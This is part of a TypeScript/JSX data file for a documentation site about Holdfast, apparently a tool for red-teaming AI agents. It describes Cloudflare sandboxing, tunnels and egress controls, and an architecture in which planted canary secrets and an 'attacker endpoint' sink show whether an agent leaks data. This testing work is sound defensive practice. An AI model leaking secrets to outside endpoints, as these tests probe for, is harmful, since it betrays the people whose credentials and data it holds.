      { id: 'sandbox', title: 'Cloudflare Containers twins', body: <p>The <Link href="/integrations/cloudflare-sandbox/"><code>cloudflare-sandbox</code></Link> provider starts your agent image in a Cloudflare Container through a Worker you deploy from <a href={`${repo}/tree/main/integrations/cloudflare/sandbox-worker`}>integrations/cloudflare/sandbox-worker</a>, built on the <a href="https://github.com/cloudflare/sandbox-sdk">Sandbox SDK</a>. The container has no direct internet; the Worker lets traffic reach only the Holdfast sink, the attack surface and your allow-list. Every request is signed. Containers need a Workers Paid plan.</p> },
      { id: 'discovery', title: 'Discovery and posture', body: <p>With a read-only API token, the <Link href="/integrations/cloudflare/"><code>cloudflare</code></Link> integration finds Workers that run agents or MCP servers, AI Gateway gateways, Vectorize indexes, AI Search instances and Tunnels, and flags agent Workers without Access, workers.dev hosts that bypass Access on a custom domain, provider keys bound to agent Workers (names only), and AI Gateways with logging, authentication or DLP off.</p> },
      { id: 'tunnel', title: 'Test a cloud agent from a laptop', body: <>
        <p>A hosted agent cannot reach the sink on your laptop. With <a href="https://github.com/cloudflare/cloudflared">cloudflared</a> installed, <code>--tunnel cloudflare</code> opens a Quick Tunnel for the run, checks that the public URL really reaches the sink, and closes it afterwards. Use <code>--tunnel-url</code> for a named tunnel you run yourself.</p>
        <CodeTabs tabs={[{ key: 't', label: 'Run', code: `$ holdfast run --agent agent.yaml --tunnel cloudflare --approve\n# the sink is reachable from the internet for the duration of the run;\n# DNS canaries cannot travel through a tunnel` }]} />
      </> },
      { id: 'access', title: 'Console behind Tunnel and Access', body: <p><a href={`${repo}/tree/main/deploy/cloudflare`}>deploy/cloudflare</a> runs the control plane with no open inbound ports through a named Tunnel, with Access in front. The server verifies the <code>Cf-Access-Jwt-Assertion</code> header itself (<code>auth.cloudflare_access.enabled</code>, <code>team_domain</code>, <code>audience</code>), maps the email to a user and, only if you turn it on, creates the user with a default role. Only the tripwire, runner and Slack callback paths bypass Access, and the guide explains the risk of each.</p> },
      { id: 'docker-egress', title: 'Network evidence for Docker twins', body: <p>Holdfast can act as the gateway for <a href="https://github.com/cloudflare/proxy-everything">proxy-everything</a> (its HTTP CONNECT protocol, implemented from the README). Run it as a sidecar in the twin&apos;s network namespace and every outbound connection reaches Holdfast with its TLS server name or HTTP host, is checked against the allow-list and joins the verdict, as Tetragon does for Kubernetes. Agents that honour <code>HTTPS_PROXY</code> can use the same gateway without the sidecar.</p> },
      { id: 'managed-agents', title: 'Claude Managed Agents and Cloudflare OS', body: <p><a href={`${repo}/tree/main/integrations/cloudflare/managed-agents`}>integrations/cloudflare/managed-agents</a> has an egress rule for <a href="https://github.com/cloudflare/claude-managed-agents">Claude Managed Agents on Cloudflare</a> that blocks and logs any request carrying a Holdfast canary. For <a href="https://github.com/cloudflare/cloudflare-os">Cloudflare OS</a> Gatekeepers and other approval queues, see the <Link href="/docs/prove/#approvals">approval firewall</Link>.</p> },
      { id: 'workers', title: 'Runs on Workers', body: <>
        <p>This website is served from Workers static assets, built from source by <a href={`${repo}/blob/main/scripts/build-pages.sh`}>scripts/build-pages.sh</a>, and the <a href={`${repo}/tree/main/examples/cloudflare-range`}>practice range</a> deploys to Workers with one command.</p>
        <p className="tm">Cloudflare and the Cloudflare logo are trademarks of Cloudflare, Inc.</p>
      </> },
    ],
  },
  {
    slug: 'architecture', title: 'Architecture',
    description: 'How Holdfast is built: a stateless control plane on PostgreSQL, outbound-only runners, canaries, the sink and a deterministic judge, signed in-toto evidence, trust boundaries and the Kubernetes deployment.',
    lede: 'A stateless control plane, runners that only dial out, and evidence anyone can check offline.',
    sections: [
      { id: 'principles', title: 'Design principles', body: <>
        <p><b>Proof, not opinion.</b> A verdict comes from evidence: a canary reaching an attacker endpoint, a forbidden process or file access, or a forbidden connection. No language model decides BREACHED or HELD. <b>Your network stays yours:</b> runners connect out and never accept inbound connections. <b>Every result is checkable offline</b> with the runner&apos;s public key. <b>Fail closed:</b> INCONCLUSIVE never counts as a pass, and a run whose lease is lost is abandoned, not reported.</p>
      </> },
      { id: 'components', title: 'Components', body: <>
        <p>The control plane (<code>holdfast-server</code>) is stateless and runs as N replicas: API, sign-in, RBAC, approvals, schedules, findings, the deployment gate, posture, notifications and the audit log. Workers run on every replica and share work through PostgreSQL row locks. Runners (<code>holdfast-runner</code>) lease runs and discovery tasks, execute them next to your agents and sign the results.</p>
        <ComponentsDiagram />
      </> },
      { id: 'run', title: 'One run, end to end', body: <>
        <p>Canaries are minted fresh for every run and shaped like real secrets, so any sighting is proof: an HTTP request, a DNS label, an email, a call or text, or the agent&apos;s own reply. The sink is the attacker&apos;s endpoint, an HTTP server plus an authoritative DNS server when a zone is delegated to the runner. The judge evaluates fixed rules over what was observed; evidence of harm always wins.</p>
        <RunSequenceDiagram />
      </> },
      { id: 'trust', title: 'Trust boundaries', body: <>
        <p>PostgreSQL is the only state. Every tenant table has an <code>org_id</code> and a forced row-level security policy, and the server connects as a role without <code>BYPASSRLS</code>, so a bug in a handler cannot read another tenant&apos;s rows. Secrets are sealed with AES-256-GCM and never returned by the API; the audit log is append-only and hash-chained.</p>
        <TrustDiagram />
      </> },
      { id: 'kubernetes', title: 'On Kubernetes', body: <>
        <p>The <code>holdfast</code> chart runs the control plane, with bundled or managed PostgreSQL. The <code>holdfast-runner</code> chart runs a runner per environment; with <code>twinBuilder.enabled</code> it clones a workload into an ephemeral <code>hf-twin-&lt;id&gt;</code> namespace, replaces every secret reference with a canary and applies a default-deny NetworkPolicy. With <code>tetragon.enabled=true</code> the runner adds kernel process and file events to the evidence. The <code>holdfast-operator</code> chart reconciles <code>AgentTest</code> resources through the public API. See <Link href="/docs/deploy/">Deploy</Link>, <Link href="/docs/runners/">Runners</Link> and <Link href="/docs/kubernetes-operator/">Kubernetes operator</Link>.</p>
        <KubernetesDiagram />
      </> },
      { id: 'scaling', title: 'Scaling', body: <p>Scale the server by adding replicas behind a load balancer. The database is sized for run metadata, not traffic. Add runners per environment; each leases one job at a time, and a crashed runner&apos;s job is handed out again after <code>runner.lease_ttl</code>, up to <code>runner.max_attempts</code>. The full design notes are in <a href={`${repo}/blob/main/ARCHITECTURE.md`}>ARCHITECTURE.md</a>.</p> },
    ],
  },
]

export const doc = (slug: string) => docs.find(d => d.slug === slug)
